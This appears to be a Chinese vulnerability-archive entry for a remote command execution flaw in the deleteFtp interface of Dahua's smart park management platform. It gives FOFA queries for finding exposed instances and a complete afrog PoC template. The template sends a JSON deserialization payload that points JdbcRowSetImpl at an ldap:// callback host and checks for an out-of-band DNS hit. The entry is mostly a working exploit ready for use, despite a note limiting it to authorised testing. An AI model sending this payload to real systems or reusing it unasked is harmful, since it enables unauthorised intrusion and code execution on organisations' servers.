---
title: 'dahua-smart-park-deleteftp-rce: 大华智慧园区综合管理平台 deleteFtp 远程命令执行'
cve: ''
severity: 高危
type: ''
vendor: 大华
product: 大华智慧园区综合管理平台
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-smart-park-deleteftp-rce.yaml
biupoc_url: https://poc.biu.life/ti/aA7Q6FcsdGxT0OG6QaS6E7NM30y1XPCuu6EyWBXN1puw_FJd4bWz_25anPvGatu7_q_cm2f3WwlQXGy_zodcFoFWhsFXY_NmN8otIlfAaQOMUtMqAvyWLYO3LPoxwRYnsju8Gqfy-_rVRpiK405W4F2hnnOHPCWWBi0
references:
- https://github.com/VulnExpo/nuclei-templates/blob/main/dahua-smart-park-deleteftp-rce.yaml
- https://zhuanlan.zhihu.com/p/670389435
- https://github.com/0day404/HV-2024-POC/blob/main/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20deleteFtp%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://github.com/laoa1573/wy876/blob/main/wpoc/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20deleteFtp%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2234673.html
- https://blog.csdn.net/wan___she__pi/article/details/138247446
- https://github.com/SleepingBag945/dddd/releases
- https://caidaome.com/?post=634
---

# dahua-smart-park-deleteftp-rce: 大华智慧园区综合管理平台 deleteFtp 远程命令执行

> 数据来源：[BiuPoC](https://poc.biu.life/ti/aA7Q6FcsdGxT0OG6QaS6E7NM30y1XPCuu6EyWBXN1puw_FJd4bWz_25anPvGatu7_q_cm2f3WwlQXGy_zodcFoFWhsFXY_NmN8otIlfAaQOMUtMqAvyWLYO3LPoxwRYnsju8Gqfy-_rVRpiK405W4F2hnnOHPCWWBi0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：大华智慧园区综合管理平台
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

大华智慧园区综合管理平台 deleteFtp 接口存在远程命令执行漏洞。fofa: body="/WPMS" || body="src=\"/WPMS/asset/common/js/jsencrypt.min.js\""

## PoC

```yaml
id: dahua-smart-park-deleteftp-rce

info:
  name: 大华智慧园区综合管理平台 deleteFtp 远程命令执行
  author: xy
  severity: critical
  verified: true
  description: |-
    大华智慧园区综合管理平台 deleteFtp 接口存在远程命令执行漏洞。
    fofa: body="/WPMS" || body="src=\"/WPMS/asset/common/js/jsencrypt.min.js\""
  tags: dahua,rce
  created: 2023/11/28

set:
  oob: oob()
  oobDNS: oob.DNS
rules:
  r0:
    request:
      method: POST
      path: /CardSolution/card/accessControl/swingCardRecord/deleteFtp
      headers:
        Content-Type: application/json
      body: |
        {"ftpUrl":{"e":{"@type":"java.lang.Class","val":"com.sun.rowset.JdbcRowSetImpl"},"f":{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://{{oobDNS}}","autoCommit":true}}}
    expression: oobCheck(oob, oob.ProtocolDNS, 3)
expression: r0()
```

独立文件：[`pocs/2025/2025_dahua-smart-park-deleteftp-rce-大华智慧园区综合管理平台-deleteftp-远程命令执行.yaml`](../../pocs/2025/2025_dahua-smart-park-deleteftp-rce-大华智慧园区综合管理平台-deleteftp-远程命令执行.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-smart-park-deleteftp-rce.yaml
- https://github.com/VulnExpo/nuclei-templates/blob/main/dahua-smart-park-deleteftp-rce.yaml
- https://zhuanlan.zhihu.com/p/670389435
- https://github.com/0day404/HV-2024-POC/blob/main/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20deleteFtp%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://github.com/laoa1573/wy876/blob/main/wpoc/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20deleteFtp%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2234673.html
- https://blog.csdn.net/wan___she__pi/article/details/138247446
- https://github.com/SleepingBag945/dddd/releases
- https://caidaome.com/?post=634
